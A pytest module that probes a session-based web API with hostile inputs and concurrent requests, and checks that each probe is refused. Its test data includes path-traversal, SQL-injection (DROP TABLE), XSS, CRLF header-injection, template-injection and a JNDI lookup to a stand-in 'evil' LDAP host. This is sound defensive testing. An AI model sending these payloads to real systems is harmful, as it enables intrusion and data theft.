"""Adversarial probes against the web layer.

Not requirement-by-requirement: these are the shapes an attacker or a confused
client actually sends — hostile session ids, concurrent writes to one session,
boundary-sized bodies, downloads for sessions that never generated anything.
Each one asserts the app answers in the R36 shape and changes nothing it
should not.
"""

from __future__ import annotations

import contextlib
import threading
import urllib.parse

import pytest

from draftsmith.core.models import StageId
from draftsmith.web.api import MAX_BODY_BYTES, MAX_MESSAGE_CHARS
from draftsmith.web.store import InMemorySessionStore

from .web_helpers import (
    app_client,
    assert_security_headers,
    drive_to_complete,
    drive_to_selection,
    error_of,
    scenario,
    script_for,
    user_messages,
)

#: Session ids a scanner would try. None may be treated as anything special.
HOSTILE_IDS = [
    pytest.param("../../etc/passwd", id="traversal"),
    pytest.param("..%2F..%2Fetc%2Fpasswd", id="encoded_traversal"),
    pytest.param("' OR 1=1 --", id="sqli"),
    pytest.param("'; DROP TABLE sessions; --", id="sqli_drop"),
    pytest.param("<script>alert(1)</script>", id="xss"),
    pytest.param("${jndi:ldap://evil/a}", id="jndi"),
    pytest.param("{{7*7}}", id="template"),
    pytest.param("%00", id="nul"),
    pytest.param("x" * 5000, id="very_long"),
    pytest.param("🚀🚀🚀", id="emoji"),
    pytest.param("session\r\nX-Injected: 1", id="header_injection"),
]


class TestHostileSessionIds:
    @pytest.mark.parametrize("session_id", HOSTILE_IDS)
    def test_a_hostile_id_is_a_plain_404_on_get(self, session_id: str) -> None:
        with app_client() as (http, _, _):
            quoted = urllib.parse.quote(session_id, safe="")
            response = http.get(f"/api/sessions/{quoted}")
            assert response.status_code == 404, response.text
            # An id whose percent-encoding decodes to a `/` never reaches the
            # route at all, so both 404 codes are correct answers; what matters
            # is that it is a plain 404 in the R36 shape either way.
            assert error_of(response)["code"] in {"unknown_session", "not_found"}
            assert_security_headers(response)

    @pytest.mark.parametrize("session_id", HOSTILE_IDS)
    def test_a_hostile_id_is_never_echoed_back(self, session_id: str) -> None:
        with app_client() as (http, _, _):
            quoted = urllib.parse.quote(session_id, safe="")
            detail = error_of(http.get(f"/api/sessions/{quoted}"))
            assert session_id not in detail["message"]
            assert session_id[:20] not in detail["message"]

    @pytest.mark.parametrize("session_id", HOSTILE_IDS)
    def test_a_hostile_id_makes_no_llm_call_and_stores_nothing(
        self, session_id: str
    ) -> None:
        with app_client() as (http, llm, store):
            quoted = urllib.parse.quote(session_id, safe="")
            http.post(f"/api/sessions/{quoted}/messages", json={"message": "x"})
            http.post(f"/api/sessions/{quoted}/select", json={"candidate_id": "a"})
            http.post(f"/api/sessions/{quoted}/deliverables")
            http.get(f"/api/sessions/{quoted}/deliverables/architecture.md")
            assert llm.calls == []
            assert len(store) == 0

    def test_a_header_injection_id_does_not_split_the_response(self) -> None:
        with app_client() as (http, _, _):
            response = http.get(
                "/api/sessions/" + urllib.parse.quote("a\r\nX-Injected: 1", safe="")
            )
            assert "x-injected" not in {name.lower() for name in response.headers}

    def test_an_id_belonging_to_another_session_is_not_reachable_by_guessing(self) -> None:
        """Server-generated UUID4s: a near-miss id is a clean 404."""
        with app_client() as (http, _, _):
            real = http.post("/api/sessions").json()["session_id"]
            near_miss = real[:-1] + ("0" if real[-1] != "0" else "1")
            assert http.get(f"/api/sessions/{near_miss}").status_code == 404


class TestHostileDeliverableNames:
    @pytest.mark.parametrize(
        "name",
        [
            "../../../etc/passwd",
            "..%2F..%2Fapi%2Fsessions",
            "architecture.md/../../secret",
            "ARCHITECTURE.MD",
            "architecture.md%00.txt",
            "",
            "terraform.zip ",
        ],
    )
    def test_a_hostile_deliverable_name_never_serves_a_file(self, name: str) -> None:
        with app_client() as (http, _, _):
            view = drive_to_complete(http)
            session_id = view["session_id"]
            http.post(f"/api/sessions/{session_id}/deliverables")
            quoted = urllib.parse.quote(name, safe="")
            response = http.get(f"/api/sessions/{session_id}/deliverables/{quoted}")
            assert response.status_code in {404, 405}, (name, response.status_code)
            if response.status_code == 404:
                assert error_of(response)["code"] in {"unknown_deliverable", "not_found"}

    def test_the_static_mount_cannot_escape_its_directory(self) -> None:
        with app_client() as (http, _, _):
            for path in (
                "/static/../api.py",
                "/static/..%2F..%2Fapi.py",
                "/static/%2e%2e/store.py",
            ):
                response = http.get(path)
                assert response.status_code in {404, 400}, path
                assert "SessionStore" not in response.text


class TestBodyBoundaries:
    def test_a_message_of_exactly_the_cap_is_accepted(self) -> None:
        """4000 chars must work; the boundary is inclusive."""
        with app_client() as (http, _, _):
            session_id = http.post("/api/sessions").json()["session_id"]
            response = http.post(
                f"/api/sessions/{session_id}/messages",
                json={"message": "y" * MAX_MESSAGE_CHARS},
            )
            assert response.status_code == 200, response.text

    def test_one_character_over_the_cap_is_422(self) -> None:
        with app_client() as (http, _, _):
            session_id = http.post("/api/sessions").json()["session_id"]
            response = http.post(
                f"/api/sessions/{session_id}/messages",
                json={"message": "y" * (MAX_MESSAGE_CHARS + 1)},
            )
            assert response.status_code == 422

    def test_the_message_cap_counts_characters_not_bytes(self) -> None:
        """4000 astral characters is 16 KB of UTF-8: under the body cap, at the
        message cap. Both limits must agree on which one applies."""
        with app_client() as (http, _, _):
            session_id = http.post("/api/sessions").json()["session_id"]
            payload = "\U0001f680" * MAX_MESSAGE_CHARS
            assert len(payload.encode("utf-8")) > MAX_MESSAGE_CHARS
            assert len(payload.encode("utf-8")) < MAX_BODY_BYTES
            response = http.post(
                f"/api/sessions/{session_id}/messages", json={"message": payload}
            )
            assert response.status_code == 200, response.text

    def test_a_body_of_exactly_the_byte_cap_is_not_413(self) -> None:
        with app_client() as (http, _, _):
            session_id = http.post("/api/sessions").json()["session_id"]
            filler = MAX_BODY_BYTES - len(b'{"message": ""}')
            payload = b'{"message": "' + b"z" * filler + b'"}'
            payload = payload[:MAX_BODY_BYTES]
            response = http.post(
                f"/api/sessions/{session_id}/messages",
                content=payload,
                headers={"Content-Type": "application/json"},
            )
            assert len(payload) == MAX_BODY_BYTES
            assert response.status_code != 413, response.status_code

    @pytest.mark.parametrize(
        "message",
        [
            "\U0001f680 emoji answer",
            "naïve café 服务器",
            "‮RTL override",
            "zero​width",
            "line\u2028separator",
            "  leading and trailing  ",
            "\t\ttabs",
        ],
    )
    def test_unicode_answers_round_trip_unchanged(self, message: str) -> None:
        with app_client() as (http, _, _):
            session_id = http.post("/api/sessions").json()["session_id"]
            view = http.post(
                f"/api/sessions/{session_id}/messages", json={"message": message}
            ).json()
            texts = [entry["text"] for entry in view["transcript"] if entry["role"] == "user"]
            assert texts == [message]

    def test_an_empty_message_is_accepted_by_the_schema(self) -> None:
        """R36 caps the maximum only; an empty answer is the engine's business,
        not the HTTP layer's. Pinned so a future length rule is a deliberate
        change rather than a surprise."""
        with app_client() as (http, _, _):
            session_id = http.post("/api/sessions").json()["session_id"]
            response = http.post(f"/api/sessions/{session_id}/messages", json={"message": ""})
            assert response.status_code == 200


class TestConcurrency:
    """What concurrent requests against one session actually do.

    A caveat that matters for reading these results: ``TestClient`` drives the
    app through a single portal, so requests issued from several threads are
    **serialized** — the observed statuses below are therefore a smoke test,
    not a race detector. Under real uvicorn the routes are ``def`` functions
    and Starlette runs each in a threadpool worker, so two requests for one
    session genuinely overlap. ``test_the_commit_is_a_read_modify_write_with_
    no_compare_and_swap`` models that interleaving directly and deterministically,
    and S26 in the test report raises it for the pm-planner.
    """

    def test_concurrent_reads_are_consistent(self) -> None:
        with app_client() as (http, _, _):
            view = drive_to_complete(http)
            session_id = view["session_id"]
            results: list[int] = []

            def read() -> None:
                results.append(http.get(f"/api/sessions/{session_id}").status_code)

            threads = [threading.Thread(target=read) for _ in range(16)]
            for thread in threads:
                thread.start()
            for thread in threads:
                thread.join()
            assert results == [200] * 16

    def test_concurrent_writes_to_one_session_never_corrupt_it(self) -> None:
        """Two messages posted at once: one may win and one may 409 or 502
        (the fixture script is finite), but the stored session must remain a
        valid, self-consistent model — never a half-applied merge."""
        script = script_for()
        with app_client(script) as (http, _, store):
            session_id = http.post("/api/sessions").json()["session_id"]
            answer = user_messages()[0]
            statuses: list[int] = []
            lock = threading.Lock()

            def post() -> None:
                response = http.post(
                    f"/api/sessions/{session_id}/messages", json={"message": answer}
                )
                with lock:
                    statuses.append(response.status_code)

            threads = [threading.Thread(target=post) for _ in range(4)]
            for thread in threads:
                thread.start()
            for thread in threads:
                thread.join()

            stored = store.get(session_id)
            assert stored is not None
            # A valid model, and the transcript alternates sanely.
            reparsed = type(stored).model_validate_json(stored.model_dump_json())
            assert reparsed.session_id == session_id
            assert reparsed.stage in set(StageId)
            roles = [entry.role for entry in reparsed.transcript]
            assert all(role in {"user", "assistant"} for role in roles)
            assert all(status in {200, 409, 500, 502} for status in statuses), statuses

    def test_the_raw_commit_without_the_lock_would_lose_an_update(self) -> None:
        """Why the per-session lock exists (S26). Driving the read-modify-write
        by hand — the shape the routes had before the review fix — loses an
        update: the second ``put`` overwrites a session the first never saw.
        The good news this also pins: the loser is *lost*, not *merged*, so the
        stored session is always one request's coherent result.
        """
        with app_client() as (http, _, store):
            session_id = http.post("/api/sessions").json()["session_id"]
            engine = http.app.state.context.engine  # type: ignore[attr-defined]

            read_a = store.get(session_id)
            read_b = store.get(session_id)
            assert read_a is not None and read_b is not None
            base_turns = len(read_a.transcript)

            result_a = engine.submit_message(read_a.model_copy(deep=True), "answer-A")
            result_b = engine.submit_message(read_b.model_copy(deep=True), "answer-B")
            store.put(result_a)
            store.put(result_b)

            stored = store.get(session_id)
            assert stored is not None
            users = [entry.content for entry in stored.transcript if entry.role == "user"]
            assert users == ["answer-B"], "last writer wins without the lock"
            assert "answer-A" not in stored.model_dump_json()
            assert len(stored.transcript) == base_turns + 2

    def test_r37_overlapping_requests_on_one_session_do_not_lose_an_update(self) -> None:
        """The fix, exercised as a genuine race rather than modelled.

        Two threads run the route's commit cycle against one session with a
        barrier inside the engine, so without the lock both would read the same
        stored state and one update would vanish. With it they serialize and
        both answers survive.
        """
        with app_client() as (http, _, store):
            session_id = http.post("/api/sessions").json()["session_id"]
            context = http.app.state.context  # type: ignore[attr-defined]
            real_submit = context.engine.submit_message
            entered = threading.Barrier(2)

            def racing_submit(session: object, message: str) -> object:
                # Both threads try to meet here *after* reading. Holding the
                # lock makes that impossible, so the barrier times out and the
                # second thread proceeds only once the first has committed.
                with contextlib.suppress(threading.BrokenBarrierError):
                    entered.wait(timeout=0.5)
                return real_submit(session, message)

            context.engine.submit_message = racing_submit
            errors: list[BaseException] = []

            def worker(message: str) -> None:
                try:
                    with context.session_lock(session_id):
                        stored = context.require_session(session_id)
                        updated = context.engine.submit_message(
                            stored.model_copy(deep=True), message
                        )
                        context.store.put(updated)
                except BaseException as exc:  # pragma: no cover - failure path
                    errors.append(exc)

            threads = [
                threading.Thread(target=worker, args=(message,))
                for message in ("answer-A", "answer-B")
            ]
            for thread in threads:
                thread.start()
            for thread in threads:
                thread.join(timeout=10)

            assert errors == []
            stored = store.get(session_id)
            assert stored is not None
            users = [entry.content for entry in stored.transcript if entry.role == "user"]
            assert sorted(users) == ["answer-A", "answer-B"], users
            assert stored.interview_turns == 3

    def test_r37_the_session_lock_is_per_session_not_global(self) -> None:
        """Two different sessions must never contend."""
        with app_client() as (http, _, _):
            first = http.post("/api/sessions").json()["session_id"]
            second = http.post("/api/sessions").json()["session_id"]
            context = http.app.state.context  # type: ignore[attr-defined]
            # A different session's lock is free while the first is held.
            with context.session_lock(first), context.session_lock(second):
                pass

    def test_r37_a_dropped_session_does_not_leak_its_lock(self) -> None:
        """The lock registry is pruned when a create fails, so it cannot grow
        past the store's cap (R33)."""
        from draftsmith.llm.client import LLMTransportError

        with app_client(script=[LLMTransportError("boom")]) as (http, _, store):
            assert http.post("/api/sessions").status_code == 502
            context = http.app.state.context  # type: ignore[attr-defined]
            assert len(store) == 0
            assert context._locks == {}

    def test_the_store_itself_is_not_corrupted_by_parallel_mutation(self) -> None:
        """Whatever the routes do above, the store's own bookkeeping must stay
        consistent when many threads write different sessions at once."""
        from draftsmith.core.models import Session

        store = InMemorySessionStore(max_sessions=200)
        errors: list[BaseException] = []

        def write(index: int) -> None:
            try:
                for repeat in range(20):
                    store.put(Session(session_id=f"s{index}"))
                    store.get(f"s{index}")
                    store.purge_expired()
                    del repeat
            except BaseException as exc:
                errors.append(exc)

        threads = [threading.Thread(target=write, args=(index,)) for index in range(8)]
        for thread in threads:
            thread.start()
        for thread in threads:
            thread.join()
        assert errors == []
        assert len(store) == 8
        assert all(store.get(f"s{index}") is not None for index in range(8))

    def test_concurrent_creates_respect_the_cap(self) -> None:
        store = InMemorySessionStore(max_sessions=1)
        script = script_for() * 4
        with app_client(script, store=store) as (http, _, _):
            statuses: list[int] = []
            lock = threading.Lock()

            def create() -> None:
                response = http.post("/api/sessions")
                with lock:
                    statuses.append(response.status_code)

            threads = [threading.Thread(target=create) for _ in range(6)]
            for thread in threads:
                thread.start()
            for thread in threads:
                thread.join()
            assert len(store) <= 1, "the cap must hold under concurrency"
            assert set(statuses) <= {201, 429, 502}


class TestDownloadsWithoutGeneration:
    @pytest.mark.parametrize(
        "name", ["architecture.md", "cost-estimate.md", "terraform.zip"]
    )
    def test_download_before_generate_is_409_for_every_name(self, name: str) -> None:
        with app_client() as (http, _, _):
            view = drive_to_complete(http)
            response = http.get(f"/api/sessions/{view['session_id']}/deliverables/{name}")
            assert response.status_code == 409
            assert error_of(response)["code"] == "not_generated"
            assert_security_headers(response)

    def test_download_in_interview_is_409_not_generated(self) -> None:
        with app_client() as (http, _, _):
            session_id = http.post("/api/sessions").json()["session_id"]
            response = http.get(
                f"/api/sessions/{session_id}/deliverables/architecture.md"
            )
            assert response.status_code == 409
            assert error_of(response)["code"] == "not_generated"

    def test_download_after_expiry_is_404_not_a_stale_bundle(self) -> None:
        """The cache is keyed by session id; an expired session must not keep
        serving its artifacts."""
        store = InMemorySessionStore(ttl_seconds=1000, clock=lambda: _clock.now)
        with app_client(store=store) as (http, _, _):
            view = drive_to_complete(http)
            session_id = view["session_id"]
            http.post(f"/api/sessions/{session_id}/deliverables")
            assert (
                http.get(
                    f"/api/sessions/{session_id}/deliverables/architecture.md"
                ).status_code
                == 200
            )
            _clock.now += 2000
            response = http.get(
                f"/api/sessions/{session_id}/deliverables/architecture.md"
            )
            assert response.status_code == 404
            assert error_of(response)["code"] == "unknown_session"

    def test_the_bundle_cache_is_pruned_when_sessions_go(self) -> None:
        with app_client() as (http, _, store):
            view = drive_to_complete(http)
            session_id = view["session_id"]
            http.post(f"/api/sessions/{session_id}/deliverables")
            cache = http.app.state.context.deliverables  # type: ignore[attr-defined]
            assert len(cache) == 1
            store.delete(session_id)
            cache.prune(store)
            assert len(cache) == 0


class _Clock:
    now = 1000.0


_clock = _Clock()


class TestMethodAndContentTypeConfusion:
    def test_a_form_encoded_body_is_refused(self) -> None:
        with app_client() as (http, _, _):
            session_id = http.post("/api/sessions").json()["session_id"]
            response = http.post(
                f"/api/sessions/{session_id}/messages", data={"message": "hello"}
            )
            assert response.status_code == 422
            error_of(response)

    def test_a_missing_body_is_refused(self) -> None:
        with app_client() as (http, _, _):
            session_id = http.post("/api/sessions").json()["session_id"]
            response = http.post(f"/api/sessions/{session_id}/messages")
            assert response.status_code == 422

    def test_a_body_on_a_bodyless_route_is_ignored(self) -> None:
        """POST /deliverables takes no body; sending one must not change the
        outcome or reach the engine."""
        with app_client() as (http, _, _):
            view = drive_to_complete(http)
            session_id = view["session_id"]
            response = http.post(
                f"/api/sessions/{session_id}/deliverables", json={"unexpected": "value"}
            )
            assert response.status_code == 200

    def test_query_parameters_are_ignored(self) -> None:
        with app_client() as (http, _, _):
            view = drive_to_selection(http)
            response = http.post(
                f"/api/sessions/{view['session_id']}/select?candidate_id=evil",
                json={"candidate_id": scenario().candidate_id},
            )
            assert response.status_code == 200
            assert response.json()["stage"] == "COMPLETE"

    def test_an_unknown_api_path_is_a_json_404_not_the_html_page(self) -> None:
        with app_client() as (http, _, _):
            response = http.get("/api/does/not/exist")
            assert response.status_code == 404
            assert response.headers["content-type"].startswith("application/json")
            error_of(response)
